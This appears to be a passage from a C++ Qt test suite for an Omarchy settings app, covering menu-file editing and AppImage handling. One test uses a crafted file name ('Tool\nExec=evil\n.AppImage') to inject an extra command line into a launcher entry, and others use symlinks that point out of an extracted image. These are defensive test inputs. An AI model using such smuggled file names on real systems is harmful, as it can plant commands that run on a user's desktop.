                  "{\n  \"learn\": {\"label\":\"Learn\"},\n  \"learn.bash\": {\"label\":\"Bash\",\"action\":\"x\"},\n"
                  "  \"about\": {\"label\":\"About\",\"action\":\"y\"}\n}\n");
        const QString menu = dir.path() + "/config/omarchy/extensions/omarchy-menu.jsonc";
        const QByteArray original =
            "{\n  // mine\n  \"about\": {\"label\":\"Me\",\"when\":\"[[ -f ~/x ]]\"},\n"
            "  \"mine\": {\n    \"label\": \"Mine\",\n    \"action\": \"z\"\n  },\n  \"learn\":{\"when\":\"false\"}\n}\n";
        writeText(menu, original);
        Store store(pathsIn(dir), sys.exec());

        const QVariantList items = store.list("menu").toList();
        QCOMPARE(items.size(), 4);
        auto find = [&](const QString &id) {
            for (const QVariant &i : store.list("menu").toList())
                if (i.toMap().value("id") == id) return i.toMap();
            return QVariantMap();
        };
        QVERIFY(find("learn").value("hidden").toBool());
        QCOMPARE(find("about").value("label").toString(), QString("Me"));
        QVERIFY(!find("mine").value("editable").toBool());
        QVERIFY(find("mine").value("custom").toBool());
        QCOMPARE(find("learn.bash").value("depth").toInt(), 1);

        // Hiding a new item adds one line; showing it takes it away again.
        QCOMPARE(store.act("menu.hide", {"learn.bash"}), QString());
        QVERIFY(readText(menu).contains("\"learn.bash\": {\"when\": \"false\"},"));
        QCOMPARE(store.act("menu.show", {"learn.bash"}), QString());
        QCOMPARE(readText(menu).toUtf8(), original);

        // Hiding an item the user customized keeps their label, and their own
        // condition comes back when it is shown.
        QCOMPARE(store.act("menu.hide", {"about"}), QString());
        QVERIFY(find("about").value("hidden").toBool());
        QCOMPARE(find("about").value("label").toString(), QString("Me"));
        QCOMPARE(store.act("menu.show", {"about"}), QString());
        QVERIFY(readText(menu).contains("[[ -f ~/x ]]"));
        QVERIFY(!find("about").value("hidden").toBool());

        // An entry over several lines is the user's to edit.
        QVERIFY(store.act("menu.hide", {"mine"}).contains("several lines"));
        QVERIFY(store.act("menu.hide", {"bad id!"}).contains("Unknown menu item"));
        QVERIFY(readText(menu).contains("// mine"));
        QVERIFY(QFileInfo::exists(menu + ".bak.omasettings-" + QDateTime::currentDateTime().toString("yyyyMMdd")));
    }

    void hidingASectionHidesWhatIsInsideItToo() {
        QTemporaryDir dir;
        FakeSystem sys;
        writeText(dir.path() + "/omarchy/default/omarchy/omarchy-menu.jsonc",
                  "{\n  \"learn\": {\"label\":\"Learn\"},\n  \"learn.bash\": {\"label\":\"Bash\"},\n"
                  "  \"learn.arch\": {\"label\":\"Arch\"},\n  \"learn.arch.wiki\": {\"label\":\"Wiki\"}\n}\n");
        const QString menu = dir.path() + "/config/omarchy/extensions/omarchy-menu.jsonc";
        const QByteArray original = "{\n  \"learn.arch\": {\"when\": \"false\"}\n}\n";
        writeText(menu, original);
        Store store(pathsIn(dir), sys.exec());
        auto hidden = [&](const QString &id) {
            for (const QVariant &i : store.list("menu").toList())
                if (i.toMap().value("id") == id) return i.toMap().value("hidden").toBool();
            return false;
        };
        // Arch was hidden by hand, but its wiki item still shows in search.
        QVERIFY(!hidden("learn.arch.wiki"));
        QCOMPARE(store.act("menu.hideInside", {""}), QString());
        QVERIFY(hidden("learn.arch.wiki"));

        // Hiding Learn hides everything in it.
        QCOMPARE(store.act("menu.hide", {"learn"}), QString());
        QVERIFY(hidden("learn") && hidden("learn.bash") && hidden("learn.arch") && hidden("learn.arch.wiki"));
        // Showing it brings back what it hid, and leaves Arch, which was
        // hidden by hand, hidden.
        QCOMPARE(store.act("menu.show", {"learn"}), QString());
        QVERIFY(!hidden("learn") && !hidden("learn.bash"));
        QVERIFY(hidden("learn.arch") && hidden("learn.arch.wiki"));
        // And showing Arch brings back its wiki item; the file is as it was
        // before any of this, less the line for Arch itself.
        QCOMPARE(store.act("menu.show", {"learn.arch"}), QString());
        QVERIFY(!hidden("learn.arch.wiki"));
        QVERIFY(!readText(menu).contains("when"));
    }

    void theMenuCanGoBackToDefault() {
        QTemporaryDir dir;
        FakeSystem sys;
        writeText(dir.path() + "/omarchy/default/omarchy/omarchy-menu.jsonc",
                  "{\n  \"learn\": {\"label\":\"Learn\"},\n  \"learn.bash\": {\"label\":\"Bash\"},\n  \"about\": {\"label\":\"About\"}\n}\n");
        const QString menu = dir.path() + "/config/omarchy/extensions/omarchy-menu.jsonc";
        writeText(menu, "{\n  \"mine\": {\n    \"label\": \"Mine\",\n    \"action\": \"z\"\n  },\n"
                        "  \"about\": {\"label\":\"Me\",\"when\":\"[[ -f ~/x ]]\"}\n}\n");
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.act("menu.hide", {"learn"}), QString());
        QCOMPARE(store.act("menu.hide", {"about"}), QString());
        QCOMPARE(store.act("menu.showAll", {""}), QString());
        for (const QVariant &i : store.list("menu").toList())
            QVERIFY2(!i.toMap().value("hidden").toBool(), qPrintable(i.toMap().value("id").toString()));
        const QString text = readText(menu);
        QVERIFY(text.contains("\"action\": \"z\""));      // their own entry stays
        QVERIFY(text.contains("[[ -f ~/x ]]"));              // and their condition comes back
        QVERIFY(!text.contains("\"false\""));
        QVERIFY(!QDir(dir.path() + "/config/omarchy/extensions").entryList({"omarchy-menu.jsonc.bak.omasettings-*-*"}).isEmpty());
    }

    void yourOwnMenuItemsCanBeAddedChangedAndRemoved() {
        QTemporaryDir dir;
        FakeSystem sys;
        writeText(dir.path() + "/omarchy/default/omarchy/omarchy-menu.jsonc",
                  "{\n  \"learn\": {\"label\":\"Learn\"},\n  \"learn.bash\": {\"label\":\"Bash\"}\n}\n");
        const QString menu = dir.path() + "/config/omarchy/extensions/omarchy-menu.jsonc";
        writeText(menu, "{\n  // mine\n  \"tool\": {\n    \"label\": \"Tool\",\n    \"action\": \"run-it --fast\",\n"
                        "    \"when\": \"true\"\n  }\n}\n");
        Store store(pathsIn(dir), sys.exec());
        auto custom = [&](const QString &id) {
            for (const QVariant &i : store.list("menuCustom").toList())
                if (i.toMap().value("id") == id) return i.toMap();
            return QVariantMap();
        };
        QCOMPARE(store.list("menuCustom").toList().size(), 1);
        QCOMPARE(custom("tool").value("action").toString(), QString("run-it --fast"));

        // A new item goes under its section, with an id made from its name
        // that doesn't clash with one already there.
        QVariantMap add{{"parent", "learn"}, {"label", "Bash"}, {"action", "man bash"}, {"icon", "X"}};
        QCOMPARE(store.act("menu.addItem", {add}), QString());
        QCOMPARE(custom("learn.bash-2").value("label").toString(), QString("Bash"));
        QCOMPARE(custom("learn.bash-2").value("parent").toString(), QString("learn"));
        QVERIFY(store.act("menu.addItem", {QVariantMap{{"label", "  "}}}).contains("name"));
        QVERIFY(store.act("menu.addItem", {QVariantMap{{"label", "A"}, {"action", "x\ny"}}}).contains("one line"));

        // Editing an entry over several lines keeps what the window doesn't
        // show, and the user's comment.
        QCOMPARE(store.act("menu.editItem", {QVariantMap{{"id", "tool"}, {"label", "My Tool"}, {"action", "run-it --fast"}}}), QString());
        QCOMPARE(custom("tool").value("label").toString(), QString("My Tool"));
        QVERIFY(readText(menu).contains("\"when\":\"true\""));
        QVERIFY(readText(menu).contains("// mine"));

        // Removing a submenu takes what is inside it too.
        QCOMPARE(store.act("menu.addItem", {QVariantMap{{"label", "Work"}}}), QString());
        QCOMPARE(store.act("menu.addItem", {QVariantMap{{"parent", "work"}, {"label", "Notes"}, {"action", "n"}}}), QString());
        QVERIFY(!custom("work.notes").isEmpty());
        QCOMPARE(store.act("menu.removeItem", {QVariantMap{{"id", "work"}}}), QString());
        QVERIFY(custom("work").isEmpty() && custom("work.notes").isEmpty());
        QVERIFY(!custom("tool").isEmpty());
        QVERIFY(!store.act("menu.removeItem", {QVariantMap{{"id", "nope"}}}).isEmpty());
    }

    void settingsCanSitAtTheTopOfTheMenu() {
        QTemporaryDir dir;
        FakeSystem sys;
        const QString menu = dir.path() + "/config/omarchy/extensions/omarchy-menu.jsonc";
        writeText(menu, "{\n  // mine\n  \"setup\": {\"when\": \"false\"},\n  \"setup.omasettings\": {\"label\":\"Settings app\",\"when\":\"false\"}\n}\n");
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.read("integration.menuPlace"), QVariant("setup"));
        QCOMPARE(store.write("integration.menuPlace", "top"), QString());
        QCOMPARE(store.read("integration.menuPlace"), QVariant("top"));
        QCOMPARE(store.read("integration.menuEntry"), QVariant(true));
        QVERIFY(!readText(menu).contains("setup.omasettings"));
        QVERIFY(readText(menu).contains("\"setup\": {\"when\": \"false\"}"));
        QVERIFY(readText(menu).contains("// mine"));
        // Turning the old switch on leaves it where it is.
        QCOMPARE(store.write("integration.menuEntry", true), QString());
        QCOMPARE(store.read("integration.menuPlace"), QVariant("top"));
        QCOMPARE(store.write("integration.menuPlace", "off"), QString());
        QVERIFY(!readText(menu).contains("omasettings"));
        QVERIFY(!store.write("integration.menuPlace", "sideways").isEmpty());
    }

    void anItemCanBeAddedToAnEmptyMenuFile() {
        QTemporaryDir dir;
        FakeSystem sys;
        const QString menu = dir.path() + "/config/omarchy/extensions/omarchy-menu.jsonc";
        writeText(menu, "{}\n");
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.act("menu.addItem", {QVariantMap{{"label", "Hi There"}, {"action", "echo hi"}}}), QString());
        QVERIFY(readText(menu).contains("\"hi-there\": {"));
    }

    void theAppsPaneListsWhatTheMenuInstallsAndRemoves() {
        QTemporaryDir dir;
        FakeSystem sys;
        writeText(dir.path() + "/omarchy/default/omarchy/omarchy-menu.jsonc",
                  "{\n"
                  "  // Omarchy's menu\n"
                  "  \"install.package\": {\"label\":\"Package\",\"action\":\"omarchy-pkg-install\"},\n"
                  "  \"install.browser\": {\"label\":\"Browser\"},\n"
                  "  \"install.browser.zen\": {\"label\":\"Zen\",\"icon\":\"Z\",\"action\":\"omarchy-install-browser zen\",\"disabled\":\"omarchy-pkg-present zen-browser-bin\"},\n"
                  "  \"remove.browser.zen\": {\"label\":\"Zen\",\"action\":\"omarchy-remove-browser zen\",\"when\":\"omarchy-pkg-present zen-browser-bin\"},\n"
                  "  \"install.editor.vscode\": {\"label\":\"VSCode\",\"action\":\"x\",\"disabled\":\"omarchy-pkg-present visual-studio-code-bin\"},\n"
                  "  \"install.editor.zed\": {\"label\":\"Zed\",\"action\":\"y\",\"disabled\":\"omarchy-pkg-present zed\"},\n"
                  "  \"install.gaming.heroic\": {\"label\":\"Heroic\",\"action\":\"h\",\"when\":\"omarchy-hw-x86\"},\n"
                  "  \"install.development.javascript\": {\"label\":\"JavaScript\"},\n"
                  "  \"install.development.javascript.node\": {\"label\":\"Node.js\",\"action\":\"n\"},\n"
                  "  \"remove.development.javascript.node\": {\"label\":\"Node.js\",\"action\":\"rn\"},\n"
                  "  \"setup.default.dictation.voxtype\": {\"label\":\"Voxtype\",\"action\":\"omarchy-default-dictation voxtype\"},\n"
                  "  \"remove.dictation.voxtype\": {\"label\":\"Voxtype\",\"action\":\"rv\",\"when\":\"omarchy-pkg-present voxtype-bin\"},\n"
                  "  \"remove.service.ssh-agent\": {\"label\":\"SSH Agent\",\"action\":\"s\"},\n"
                  "  \"setup.default.agent\": {\"label\":\"Agent\"},\n"
                  "  \"setup.default.agent.claude\": {\"label\":\"Claude\",\"action\":\"omarchy-default-agent claude\"},\n"
                  "  \"setup.default.agent.hermes\": {\"label\":\"Hermes\",\"action\":\"omarchy-default-agent hermes\"},\n"
                  "  \"install.ai.claude\": {\"label\":\"Claude Desktop\",\"action\":\"c\",\"disabled\":\"omarchy-pkg-present claude-desktop\"},\n"
                  "  \"remove.ai.claude\": {\"label\":\"Claude Desktop\",\"action\":\"rc\"},\n"
                  "  \"remove.ai.hermes\": {\"label\":\"Hermes Desktop\",\"action\":\"rh\"},\n"
                  "  \"install.style.theme\": {\"label\":\"Theme\",\"action\":\"t\"}\n"
                  "}\n");
        Store store(pathsIn(dir), sys.exec());
        auto items = [&]() {
            QHash<QString, QVariantMap> byKey;
            for (const QVariant &v : store.list("software").toList())
                byKey.insert(v.toMap().value("key").toString(), v.toMap());
            return byKey;
        };
        QHash<QString, QVariantMap> all = items();
        // Apps, tools, dictation, and coding agents; not the SSH agent
        // switch or themes.
        QCOMPARE(QSet<QString>(all.keyBegin(), all.keyEnd()),
                 (QSet<QString>{"package", "browser.zen", "editor.vscode", "editor.zed", "gaming.heroic",
                                "development.javascript.node", "dictation.voxtype", "agent.claude", "agent.hermes",
                                "ai.claude"}));
        QCOMPARE(all["agent.claude"].value("installId").toString(), QString("setup.default.agent.claude"));
        QCOMPARE(all["agent.claude"].value("category").toString(), QString("agent"));
        // The agent menu has no installed check; omarchy-default-agent's own is used.
        QVERIFY(all["agent.claude"].value("known").toBool());
        // Hermes comes with its desktop app, so removing it is the app's
        // removal; Claude Desktop's removal is not the Claude agent's.
        QCOMPARE(all["agent.hermes"].value("removeId").toString(), QString("remove.ai.hermes"));
        QVERIFY(!all["agent.hermes"].value("dropRemove").toBool());
        QCOMPARE(all["agent.claude"].value("removeId").toString(), QString());
        QVERIFY(all["agent.claude"].value("dropRemove").toBool());
        QCOMPARE(all["browser.zen"].value("removeId").toString(), QString("remove.browser.zen"));
        QCOMPARE(all["development.javascript.node"].value("label").toString(), QString("Node.js (JavaScript)"));
        QCOMPARE(all["dictation.voxtype"].value("installId").toString(), QString("setup.default.dictation.voxtype"));
        QCOMPARE(all["package"].value("category").toString(), QString("tools"));
        QVERIFY(!all["package"].value("known").toBool());
        // Without a removal in the menu, the package it checks for can go.
        QCOMPARE(all["editor.zed"].value("package").toString(), QString("zed"));
        QVERIFY(all["editor.zed"].value("dropRemove").toBool());
        QVERIFY(!all["browser.zen"].value("dropRemove").toBool());

        // The menu's conditions decide what's installed and available.
        sys.answerPrefix("bash -c", "");
        all = items();
        QVERIFY(!all["browser.zen"].value("installed").toBool());
        QVERIFY(!all["gaming.heroic"].value("available").toBool());
        sys.prefixAnswers.clear();
        sys.answerPrefix("bash -c", "i:browser.zen\na:gaming.heroic\ni:agent.claude\n");
        all = items();
        QVERIFY(all["browser.zen"].value("installed").toBool());
        QVERIFY(all["agent.claude"].value("installed").toBool());
        QVERIFY(all["gaming.heroic"].value("available").toBool());
        QVERIFY(!all["editor.zed"].value("installed").toBool());
    }

    void appImagesAreFoundByTheirHeaders() {
        QTemporaryDir dir;
        const QString image = dir.path() + "/a.AppImage", plain = dir.path() + "/plain";
        writeText(image, fakeElf("gh-releases-zsync|kem-a|AppManager|latest|*x86_64.AppImage.zsync"));
        writeText(plain, fakeElf("", false));
        QVERIFY(Store::isAppImage(image));
        QVERIFY(!Store::isAppImage(plain));
        QCOMPARE(Store::appImageUpdateInfo(image), QString("gh-releases-zsync|kem-a|AppManager|latest|*x86_64.AppImage.zsync"));
        QCOMPARE(Store::appImageUpdateInfo(plain), QString());
    }

    void appImagesAreListedFromTheLauncherApplicationsAndDownloads() {
        QTemporaryDir dir;
        FakeSystem sys;
        Paths paths = pathsIn(dir);
        paths.data = dir.path() + "/data";
        const QString launched = dir.path() + "/elsewhere/Tool.AppImage";
        writeText(launched, fakeElf("zsync|https://example.com/tool.zsync"));
        writeText(paths.data + "/applications/tool.desktop",
                  "[Desktop Entry]\nName=Tool\nExec=\"" + launched.toUtf8() + "\" %U\nIcon=tool\nX-AppImage-Version=1.2\n");
        writeText(paths.data + "/icons/hicolor/256x256/apps/tool.png", "png");
        writeText(paths.home + "/Applications/Loose.AppImage", fakeElf(""));
        writeText(paths.home + "/Applications/notes.txt", "not an app");
        writeText(paths.downloads + "/Fresh.AppImage", fakeElf(""));
        Store store(paths, sys.exec());
        QHash<QString, QVariantMap> byName;
        for (const QVariant &v : store.list("appimages").toList())
            byName.insert(v.toMap().value("name").toString(), v.toMap());
        QCOMPARE(QSet<QString>(byName.keyBegin(), byName.keyEnd()), (QSet<QString>{"Tool", "Loose", "Fresh"}));
        QCOMPARE(byName["Tool"].value("icon").toString(), paths.data + "/icons/hicolor/256x256/apps/tool.png");
        QCOMPARE(byName["Tool"].value("version").toString(), QString("1.2"));
        QCOMPARE(byName["Tool"].value("updateKind").toString(), QString("zsync"));
        QVERIFY(byName["Tool"].value("integrated").toBool());
        QCOMPARE(byName["Tool"].value("location").toString(), QString("elsewhere"));
        QVERIFY(!byName["Loose"].value("integrated").toBool());
        QCOMPARE(byName["Loose"].value("location").toString(), QString("applications"));
        QCOMPARE(byName["Fresh"].value("location").toString(), QString("downloads"));
    }

    void anAppImageWithoutANameIsNamedLikeAnApp() {
        QCOMPARE(Store::appImageName("/a/atomic-chat-2.3.5-linux-x86_64.AppImage"), QString("Atomic Chat"));
        QCOMPARE(Store::appImageName("/a/LM-Studio-0.3.5-x86_64.AppImage"), QString("LM Studio"));
        QCOMPARE(Store::appImageName("/a/lichii-linux-x86_64.appimage"), QString("Lichii"));
        QCOMPARE(Store::appImageName("/a/Fresh-v1.0.AppImage"), QString("Fresh"));
        QCOMPARE(Store::appImageName("/a/kdenlive_24.12_amd64.AppImage"), QString("Kdenlive"));
        QCOMPARE(Store::appImageName("/a/x86_64.AppImage"), QString("x86_64"));
    }

    void appImagesSettingsNamedByTheirFileGetTheirAppName() {
        QTemporaryDir dir;
        FakeSystem sys;
        Paths paths = pathsIn(dir);
        paths.data = dir.path() + "/data";
        const QString ours = paths.home + "/Applications/atomic-chat-2.3.5-linux-x86_64.AppImage";
        const QString theirs = paths.home + "/Applications/other-1.0.AppImage";
        writeText(ours, fakeElf(""));
        writeText(theirs, fakeElf(""));
        const QString ourEntry = paths.data + "/applications/appimage-atomic-chat.desktop";
        writeText(ourEntry, "[Desktop Entry]\nType=Application\nName=atomic-chat-2.3.5-linux-x86_64\nExec=\"" + ours.toUtf8()
                  + "\" %U\nX-Omasettings-AppImage=true\n");
        writeText(paths.data + "/applications/other.desktop", "[Desktop Entry]\nName=other-1.0\nExec=\"" + theirs.toUtf8() + "\"\n");
        writeText(paths.downloads + "/new-tool-2.0-x86_64.AppImage", fakeElf(""));
        Store store(paths, sys.exec());
        QStringList names;
        for (const QVariant &v : store.list("appimages").toList())
            names << v.toMap().value("name").toString();
        names.sort();
        QCOMPARE(names, (QStringList{"Atomic Chat", "New Tool", "other-1.0"}));
        // The launcher shows the same name: the entry Settings wrote is fixed,
        // and someone else's is left alone.
        QVERIFY(readText(ourEntry).contains("\nName=Atomic Chat\n"));
        QVERIFY(readText(paths.data + "/applications/other.desktop").contains("Name=other-1.0\n"));
    }

    void anAddedAppImageMovesToApplicationsAndTheLauncher() {
        QTemporaryDir dir;
        FakeSystem sys;
        Paths paths = pathsIn(dir);
        paths.data = dir.path() + "/data";
        const QString from = paths.downloads + "/Fresh-1.0.AppImage";
        writeText(from, fakeElf(""));
        writeText(paths.downloads + "/fake.AppImage", "not one");
        Store store(paths, sys.exec());
        QVERIFY(!store.act("appimage.add", {paths.downloads + "/fake.AppImage"}).isEmpty());
        QCOMPARE(store.act("appimage.add", {from}), QString());
        const QString to = paths.home + "/Applications/Fresh-1.0.AppImage";
        QVERIFY(!QFileInfo::exists(from));
        QVERIFY(QFileInfo(to).isExecutable());
        // Nothing could be extracted here, so the name comes from the file's.
        const QString entry = readText(paths.data + "/applications/appimage-fresh-1.0.desktop");
        QVERIFY(entry.contains("Name=Fresh\n"));
        QVERIFY(entry.contains("Exec=\"" + to + "\" %U"));
        QVERIFY(entry.contains("X-Omasettings-AppImage=true"));
        // Adding it again is refused rather than overwriting it.
        writeText(from, fakeElf(""));
        QVERIFY(!store.act("appimage.add", {from}).isEmpty());

        // Removing it trashes it and takes it out of the launcher.
        QCOMPARE(store.act("appimage.remove", {to}), QString());
        QVERIFY(sys.calls.contains("gio trash " + to));
        QVERIFY(!QFileInfo::exists(paths.data + "/applications/appimage-fresh-1.0.desktop"));
        QVERIFY(!store.act("appimage.remove", {dir.path() + "/nowhere.AppImage"}).isEmpty());
    }

    void appImagesArePickedWithoutAnExtensionFilter() {
        QTemporaryDir dir;
        FakeSystem sys;
        Paths paths = pathsIn(dir);
        paths.data = dir.path() + "/data";
        // One named the usual way, one with no extension at all.
        writeText(paths.downloads + "/Tool-1.0.AppImage", fakeElf(""));
        writeText(paths.downloads + "/Bare", fakeElf(""));
        sys.answer("omarchy-file-select --title Choose AppImages --multiple",
                   (paths.downloads + "/Tool-1.0.AppImage\n" + paths.downloads + "/Bare\n").toUtf8());
        Store store(paths, sys.exec());
        QCOMPARE(store.act("appimage.add", {}), QString());
        QVERIFY(QFileInfo::exists(paths.home + "/Applications/Tool-1.0.AppImage"));
        QVERIFY(QFileInfo::exists(paths.home + "/Applications/Bare"));
        QVERIFY(!sys.calls.filter("omarchy-file-select").first().contains("--extensions"));

        // Whatever else is picked is refused.
        writeText(paths.downloads + "/notes.txt", "hello");
        sys.answer("omarchy-file-select --title Choose AppImages --multiple", (paths.downloads + "/notes.txt\n").toUtf8());
        QVERIFY(store.act("appimage.add", {}).contains("not an AppImage"));
        QVERIFY(QFileInfo::exists(paths.downloads + "/notes.txt"));
    }

    void aDownloadedVersionIsMatchedToTheOneAddedAndReplacesIt() {
        QTemporaryDir dir;
        FakeSystem sys;
        Paths paths = pathsIn(dir);
        paths.data = dir.path() + "/data";
        const QString tool = paths.home + "/Applications/tool-1.0-x86_64.AppImage";
        writeText(tool, fakeElf("gh-releases-zsync|Me|tool|latest|tool-*.zsync"));
        writeText(paths.data + "/applications/appimage-tool-1.0-x86_64.desktop",
                  "[Desktop Entry]\nName=Tool\nExec=\"" + tool.toUtf8() + "\" %U\nX-AppImage-Version=1.0\nX-Omasettings-AppImage=true\n");
        writeText(paths.home + "/Applications/Other-1.0.AppImage", fakeElf(""));
        // By who publishes it, whatever the file is called.
        writeText(paths.downloads + "/Tool_v1.2_amd64.AppImage", fakeElf("gh-releases-zsync|me|tool|latest|tool-*.zsync"));
        // The same name, but someone else's project: not a version of it.
        writeText(paths.downloads + "/tool-2.0-x86_64.AppImage", fakeElf("gh-releases-zsync|fork|tool|latest|tool-*.zsync"));
        // No update information: by the name without version and architecture.
        writeText(paths.downloads + "/Other-0.9-linux-x86_64.AppImage", fakeElf(""));
        Store store(paths, sys.exec());
        QHash<QString, QVariantMap> byFile;
        for (const QVariant &v : store.list("appimages").toList())
            byFile.insert(QFileInfo(v.toMap().value("path").toString()).fileName(), v.toMap());
        QCOMPARE(byFile["Tool_v1.2_amd64.AppImage"].value("replaces").toString(), tool);
        QCOMPARE(byFile["Tool_v1.2_amd64.AppImage"].value("compare").toString(), QString("newer"));
        QCOMPARE(byFile["Tool_v1.2_amd64.AppImage"].value("replacesVersion").toString(), QString("1.0"));
        QVERIFY(!byFile["tool-2.0-x86_64.AppImage"].contains("replaces"));
        QCOMPARE(byFile["Other-0.9-linux-x86_64.AppImage"].value("replaces").toString(), paths.home + "/Applications/Other-1.0.AppImage");
        QCOMPARE(byFile["Other-0.9-linux-x86_64.AppImage"].value("compare").toString(), QString("older"));

        // Nothing checked where the download came from, and the list says so.
        QCOMPARE(byFile["Tool_v1.2_amd64.AppImage"].value("verified"), QVariant(false));

        QVERIFY(!store.act("appimage.replace", {paths.downloads + "/tool-2.0-x86_64.AppImage", "unverified"}).isEmpty());
        // Replacing needs saying so; without it nothing moves.
        QVERIFY(!store.act("appimage.replace", {paths.downloads + "/Tool_v1.2_amd64.AppImage"}).isEmpty());
        QVERIFY(QFileInfo::exists(paths.downloads + "/Tool_v1.2_amd64.AppImage"));
        QVERIFY(!sys.calls.contains("gio trash " + tool));
        QCOMPARE(store.act("appimage.replace", {paths.downloads + "/Tool_v1.2_amd64.AppImage", "unverified"}), QString());
        // The old one went to the trash; the new one has its name and a launcher entry.
        QVERIFY(sys.calls.contains("gio trash " + tool));
        const QString fresh = paths.home + "/Applications/Tool_v1.2_amd64.AppImage";
        QVERIFY(QFileInfo(fresh).isExecutable());
        QVERIFY(!QFileInfo::exists(paths.downloads + "/Tool_v1.2_amd64.AppImage"));
        QVERIFY(!QFileInfo::exists(paths.data + "/applications/appimage-tool-1.0-x86_64.desktop"));
        QVERIFY(readText(paths.data + "/applications/appimage-tool_v1.2_amd64.desktop").contains("Exec=\"" + fresh + "\" %U"));
    }

    // The name and icon come out of the squashfs after the runtime, read by
    // unsquashfs: the AppImage itself never runs.
    void anAppImageIsReadWithoutRunningIt() {
        QTemporaryDir dir;
        FakeSystem sys;
        Paths paths = pathsIn(dir);
        paths.data = dir.path() + "/data";
        const QByteArray runtime = fakeElf("");
        const QString image = paths.home + "/Applications/Tool-1.0.AppImage";
        writeText(image, runtime + "hsqs" + QByteArray(60, '\0'));
        writeText(dir.path() + "/secret.desktop", "[Desktop Entry]\nName=Secret\n");
        writeText(dir.path() + "/outside/icon.png", "not theirs");
        // What unsquashfs would write: a .desktop that is a link out, the real
        // one, and a .DirIcon that is a link to the icon inside.
        sys.onRun = [&](const QString &program, const QStringList &args) {
            if (program != "unsquashfs")
                return;
            const QString root = args.value(args.indexOf("-d") + 1);
            QDir().mkpath(root);
            const QStringList patterns = args.mid(args.indexOf(image) + 1);
            if (patterns.contains("*.desktop")) {
                QFile::link(dir.path() + "/secret.desktop", root + "/a-link.desktop");
                writeText(root + "/tool.desktop", "[Desktop Entry]\nName=Real Tool\nComment=Bad\\nKey=1\n");
                QFile::link("usr/share/icons/tool.png", root + "/.DirIcon");
            } else if (patterns == QStringList{"usr/share/icons/tool.png"}) {
                writeText(root + "/usr/share/icons/tool.png", "png");
            }
        };
        Store store(paths, sys.exec());
        QCOMPARE(store.act("appimage.integrate", {image}), QString());
        QVERIFY(sys.calls.filter("--appimage-extract").isEmpty());
        const QStringList unsquashfs = sys.calls.filter(QRegularExpression("^unsquashfs "));
        QCOMPARE(unsquashfs.size(), 2);
        QVERIFY2(unsquashfs[0].startsWith(QStringLiteral("unsquashfs -no-xattrs -o %1 -d ").arg(runtime.size())), qPrintable(unsquashfs[0]));
        QVERIFY(unsquashfs[0].endsWith(" " + image + " *.desktop .DirIcon"));
        QVERIFY(unsquashfs[1].endsWith(" " + image + " usr/share/icons/tool.png"));
        const QString entry = readText(paths.data + "/applications/appimage-tool-1.0.desktop");
        QVERIFY(entry.contains("\nName=Real Tool\n"));
        QVERIFY(!entry.contains("Secret"));
        // An escaped line break in a value is left out rather than passed on.
        QVERIFY(!entry.contains("Comment="));
        const QString icon = paths.data + "/icons/omasettings-appimages/tool-1.0.png";
        QVERIFY(entry.contains("Icon=" + icon + "\n"));
        QCOMPARE(readText(icon), QString("png"));

        // An icon behind a folder that links out of the AppImage is not taken.
        sys.calls.clear();
        sys.onRun = [&](const QString &program, const QStringList &args) {
            const QString root = args.value(args.indexOf("-d") + 1);
            QDir().mkpath(root);
            const QStringList patterns = args.mid(args.indexOf(image) + 1);
            if (program == "unsquashfs" && patterns.contains(".DirIcon"))
                QFile::link("share/icon.png", root + "/.DirIcon");
            else if (program == "unsquashfs")
                QFile::link(dir.path() + "/outside", root + "/share");
        };
        QFile::remove(icon);
        QCOMPARE(store.act("appimage.integrate", {image}), QString());
        QCOMPARE(sys.calls.filter(QRegularExpression("^unsquashfs ")).size(), 2);
        QVERIFY(readText(paths.data + "/applications/appimage-tool-1.0.desktop").contains("Icon=application-x-executable\n"));
        QVERIFY(!QFileInfo::exists(icon));

        // Without unsquashfs, it says so.
        sys.onRun = nullptr;
        sys.prefixAnswers.insert("unsquashfs", ProcResult{false, -1, {}, {}});
        QVERIFY(store.act("appimage.integrate", {image}).contains("unsquashfs"));
    }

    // A file name can't add lines to the launcher entry, and a % in it is
    // not a field code.
    void anAppImagesNameCannotRewriteItsLauncherEntry() {
        QTemporaryDir dir;
        FakeSystem sys;
        Paths paths = pathsIn(dir);
        paths.data = dir.path() + "/data";
        const QString bad = paths.home + "/Applications/Tool\nExec=evil\n.AppImage";
        writeText(bad, fakeElf(""));
        Store store(paths, sys.exec());
        QVERIFY(!store.act("appimage.integrate", {bad}).isEmpty());
        QVERIFY(QDir(paths.data + "/applications").entryList({"*.desktop"}, QDir::Files).isEmpty());
        const QString downloaded = paths.downloads + "/Other\r1.0.AppImage";
        writeText(downloaded, fakeElf(""));
        QVERIFY(!store.act("appimage.add", {downloaded}).isEmpty());
        QVERIFY(QFileInfo::exists(downloaded));

        const QString odd = paths.home + "/Applications/100%-tool.AppImage";
        writeText(odd, fakeElf(""));
        QCOMPARE(store.act("appimage.integrate", {odd}), QString());
        const QString entry = readText(paths.data + "/applications/appimage-100--tool.desktop");
        QVERIFY2(entry.contains("\nExec=\"" + paths.home + "/Applications/100%%-tool.AppImage\" %U\n"), qPrintable(entry));
        QVERIFY(entry.contains("\nTryExec=" + odd + "\n"));
        // And it is still recognized as the entry for that file.
        bool integrated = false;
        for (const QVariant &v : store.list("appimages").toList())
            if (v.toMap().value("path") == odd)
                integrated = v.toMap().value("integrated").toBool();
        QVERIFY(integrated);
    }

    void appImageUpdatesAreFoundByTheReleasesChecksum() {
        QTemporaryDir dir;
        FakeSystem sys;
        Paths paths = pathsIn(dir);
        paths.data = dir.path() + "/data";
        const QString image = paths.home + "/Applications/Tool.AppImage";
        const QByteArray bytes = fakeElf("gh-releases-zsync|me|tool|latest|Tool-*-x86_64.AppImage.zsync");
        writeText(image, bytes);
        const QString sha1 = QString::fromLatin1(QCryptographicHash::hash(bytes, QCryptographicHash::Sha1).toHex());
        sys.answer("curl -fsSL --proto =https --proto-redir =https --max-time 20 -H Accept: application/vnd.github+json https://api.github.com/repos/me/tool/releases/latest",
                   "{\"assets\": [{\"name\": \"Tool-2.0-x86_64.AppImage\", \"browser_download_url\": \"https://github.com/me/tool/releases/download/v2/Tool-2.0-x86_64.AppImage\"},"
                   " {\"name\": \"Tool-2.0-x86_64.AppImage.zsync\", \"browser_download_url\": \"https://github.com/me/tool/releases/download/v2/Tool-2.0-x86_64.AppImage.zsync\"}]}");
